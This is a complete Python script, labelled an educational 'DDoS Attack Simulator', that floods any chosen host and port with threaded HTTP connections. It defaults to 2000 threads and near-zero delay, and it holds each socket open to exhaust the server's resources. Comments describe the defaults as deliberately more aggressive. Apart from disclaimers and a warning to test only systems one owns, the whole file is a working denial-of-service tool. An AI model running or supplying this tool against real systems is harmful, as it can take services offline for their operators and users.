#!/usr/bin/env python3
"""
DDoS Attack Simulator - Educational Purpose Only
This script simulates a Distributed Denial of Service attack for demonstration purposes.
Only use against systems you own or have explicit permission to test.
"""

import socket
import threading
import time
import sys
import argparse
from concurrent.futures import ThreadPoolExecutor
import signal

class DDosSimulator:
    def __init__(self, target, port, num_threads=2000, delay=0.001):  # More aggressive defaults
        self.target = target
        self.port = port
        self.num_threads = num_threads
        self.delay = delay
        self.successful_connections = 0
        self.failed_connections = 0
        self.lock = threading.Lock()
        self.running = True
        
        # Setup signal handler for graceful shutdown
        signal.signal(signal.SIGINT, self.signal_handler)
    
    def signal_handler(self, signum, frame):
        print("\n[!] Stopping attack...")
        self.running = False
        sys.exit(0)
    
    def attack_worker(self):
        """Single attack worker that creates a connection and sends HTTP request"""
        if not self.running:
            return
            
        try:
            # Create socket with shorter timeout for faster attempts
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            
            # Connect to target
            s.connect((self.target, self.port))
            
            # Send HTTP request (keep connection alive briefly)
            request = f"GET /?attack={time.time()} HTTP/1.1\r\nHost: {self.target}\r\nConnection: keep-alive\r\n\r\n"
            s.sendall(request.encode("ascii"))
            
            # Read response to consume server resources
            try:
                response = s.recv(1024)
            except:
                pass
            
            # Keep connection open much longer to exhaust server resources
            time.sleep(2.0)  # Hold connections for 2 seconds instead of 0.1
            s.close()
            
            with self.lock:
                self.successful_connections += 1
                
        except Exception as e:
            with self.lock:
                self.failed_connections += 1
    
    def status_monitor(self):
        """Monitor and display attack status"""
        while self.running:
            with self.lock:
                success = self.successful_connections
                failed = self.failed_connections
                total = success + failed
            
            if total > 0:
                success_rate = (success / total) * 100
                print(f"\r[*] Connections - Success: {success} | Failed: {failed} | Rate: {success_rate:.1f}%", end="", flush=True)
            
            time.sleep(1)
    
    def run_attack(self):
        """Execute the DDoS simulation"""
        print(f"[+] Starting DDoS simulation against {self.target}:{self.port}")
        print(f"[+] Threads: {self.num_threads} | Delay: {self.delay}s")
        print("[+] Press Ctrl+C to stop\n")
        
        # Start status monitor
        monitor_thread = threading.Thread(target=self.status_monitor, daemon=True)
        monitor_thread.start()
        
        # Use ThreadPoolExecutor for better thread management
        with ThreadPoolExecutor(max_workers=self.num_threads) as executor:
            try:
                while self.running:
                    # Submit attack workers continuously
                    futures = []
                    for _ in range(min(50, self.num_threads)):  # Batch submissions
                        if not self.running:
                            break
                        future = executor.submit(self.attack_worker)
                        futures.append(future)
                        time.sleep(self.delay)
                    
                    # Brief pause between batches
                    time.sleep(0.1)
                    
            except KeyboardInterrupt:
                self.running = False
        
        print(f"\n[+] Attack finished. Total successful connections: {self.successful_connections}")
        print(f"[+] Total failed connections: {self.failed_connections}")

def main():
    parser = argparse.ArgumentParser(
        description="DDoS Attack Simulator - Educational Purpose Only",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python main.py --target localhost --port 8080 --threads 500
  python main.py --target 192.168.1.100 --port 80 --threads 1000 --delay 0.01

WARNING: Only use against systems you own or have explicit permission to test!
        """
    )
    
    parser.add_argument("--target", default="localhost", 
                       help="Target hostname or IP address (default: localhost)")
    parser.add_argument("--port", type=int, default=8080,
                       help="Target port (default: 8080)")
    parser.add_argument("--threads", type=int, default=2000,
                       help="Number of concurrent threads (default: 2000)")
    parser.add_argument("--delay", type=float, default=0.0001,
                       help="Delay between requests in seconds (default: 0.0001)")
    
    args = parser.parse_args()
    
    # Validate arguments
    if args.threads <= 0 or args.threads > 10000:
        print("Error: Number of threads must be between 1 and 10000")
        sys.exit(1)
    
    if args.port <= 0 or args.port > 65535:
        print("Error: Port must be between 1 and 65535")
        sys.exit(1)
    
    # Create and run the simulator
    simulator = DDosSimulator(args.target, args.port, args.threads, args.delay)
    simulator.run_attack()

if __name__ == "__main__":
    main()
